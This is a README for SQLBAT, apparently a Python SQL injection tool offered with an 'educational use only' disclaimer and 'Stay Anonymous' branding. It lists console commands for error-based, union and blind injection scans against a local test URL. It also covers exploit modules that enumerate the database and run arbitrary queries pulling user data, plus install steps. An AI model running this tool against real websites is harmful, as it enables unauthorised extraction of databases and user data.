# SQLBAT
Web security testing Only educational purposes do not harm unauthorised website's 


<h1 align="center">
  <img src="https://readme-typing-svg.demolab.com?font=Fira+Code&weight=700&size=42&pause=1000&color=FF0000&center=true&vCenter=true&width=700&lines=SQLBAT+%E2%80%A2+SQL+INJECTION+TOOL;Educational+Use+Only;Stay+Anonymous" alt="Typing SVG" />
</h1>

<p align="center">
  <img src="https://img.shields.io/badge/STATUS-ACTIVE-00FF00?style=for-the-badge&logo=statuspage&logoColor=white" />
  <img src="https://img.shields.io/badge/PYTHON-3.x-FF0000?style=for-the-badge&logo=python&logoColor=white" />
  <img src="https://img.shields.io/badge/LICENSE-MIT-00FF00?style=for-the-badge" />
</p>

<p align="center">
  <img src="https://capsule-render.vercel.app/api?type=waving&color=0:FF0000,100:00FF00&height=120&section=header&text=SQLBAT&fontSize=50&fontColor=ffffff&animation=fadeIn" />
</p>

---
<img width="720" height="956" alt="IMG_20261221_135613" src="https://github.com/user-attachments/assets/71853e06-9f64-4974-994c-3683c32a7f7f" />


USE 

sqlbat > url http://127.0.0.1:8000/user?id=1
sqlbat > param id
sqlbat > use scan/sqli_error
sqlbat scan/sqli_error > run
sqlbat scan/sqli_error > back

sqlbat > use scan/sqli_union
sqlbat scan/sqli_union > set EXTRACT database()
sqlbat scan/sqli_union > run
sqlbat scan/sqli_union > back

sqlbat > use scan/sqli_blind
sqlbat scan/sqli_blind > set MODE bool
sqlbat scan/sqli_blind > set EXTRACT sqlite_version()
sqlbat scan/sqli_blind > set EXTRACT_LEN 10
sqlbat scan/sqli_blind > run
sqlbat scan/sqli_blind > back

sqlbat > use exploit/sqli_enum
sqlbat exploit/sqli_enum > run
sqlbat exploit/sqli_enum > back

sqlbat > use exploit/sqli_query
sqlbat exploit/sqli_query > set SQL SELECT group_concat(name) FROM users
sqlbat exploit/sqli_query > run
sqlbat exploit/sqli_query > back

sqlbat > findings
sqlbat > exit



```bash
    
    
 pkg install git -y

 pkg install python -y
    
git clone https://github.com/anonmoty/SQLBAT.git
cd SQLBAT

python main.py 

